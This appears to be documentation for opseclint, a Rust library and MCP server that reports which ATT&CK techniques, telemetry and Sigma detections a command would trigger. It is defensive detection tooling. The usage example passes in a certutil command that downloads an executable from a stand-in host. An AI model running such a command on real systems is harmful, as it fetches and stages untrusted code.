# Library and agents

## Rust library: `opseclint-core`

The knowledge base, the `match` engine and the Sigma evaluator are published as
[`opseclint-core`](https://crates.io/crates/opseclint-core), the same code the
CLI runs.

```bash
cargo add opseclint-core
```

```rust
use opseclint_core::{analyzer, kb, Platform};

let kb = kb::load(Platform::WindowsSysmon)?;
let report = analyzer::analyze("certutil -urlcache -f http://x/a.exe a.exe", &kb);
```

API docs: [docs.rs/opseclint-core](https://docs.rs/opseclint-core).

!!! warning "Keep INDETERMINATE as its own value"
    Rule evaluation is three-valued. `INDETERMINATE` means the input could not
    answer the question. In a library, where no human reads the report, it is
    easy to fold it into "not detected". Don't.

## MCP server: `opseclint-mcp`

[`opseclint-mcp`](https://crates.io/crates/opseclint-mcp) is an
[MCP](https://modelcontextprotocol.io) server over the same knowledge base, so
an AI agent doing security work can ask what a command emits instead of
guessing.

```bash
cargo install opseclint-mcp
```

Register it with your MCP client:

```json
{
  "mcpServers": {
    "opseclint": { "command": "opseclint-mcp" }
  }
}
```

For Claude Code, that is `claude mcp add opseclint -- opseclint-mcp`.

### Tools

| Tool | Does |
| ---- | ---- |
| `analyze_command` | What a command emits: techniques, telemetry, detections, score |
| `lookup_technique` | What the knowledge base models for an ATT&CK technique |
| `evaluate_sigma_rule` | Run a Sigma rule against a command |
| `explain_sigma_rule` | The [`--explain`](sigma.md#explain-a-rule-explain) analysis, with your benign commands passed inline |
| `check_feasibility` | The [`--feasibility`](feasibility.md) analysis: an auditd config, a Sysmon config or a SIEM field list plus Sigma rules in, `dead` / `live` / `unknown` / `not_analyzed` out |
| `describe_coverage` | What is and isn't modeled, so "nothing matched" can be told apart from "not modeled" |

It speaks stdio, makes no network calls, and reads no files: rules and configs
are passed inline rather than by path.

### Designed so an agent can't invent stealth

Agents amplify whatever they are given, so an `indeterminate` silently rounded
to "not detected" is worse than no answer: it manufactures evidence of stealth
out of an honest abstention. So no result field is a boolean about detection,
every result carries a `limits` list naming what it does not establish, and
`describe_coverage` exists so "nothing matched" is always distinguishable from
"not modeled".
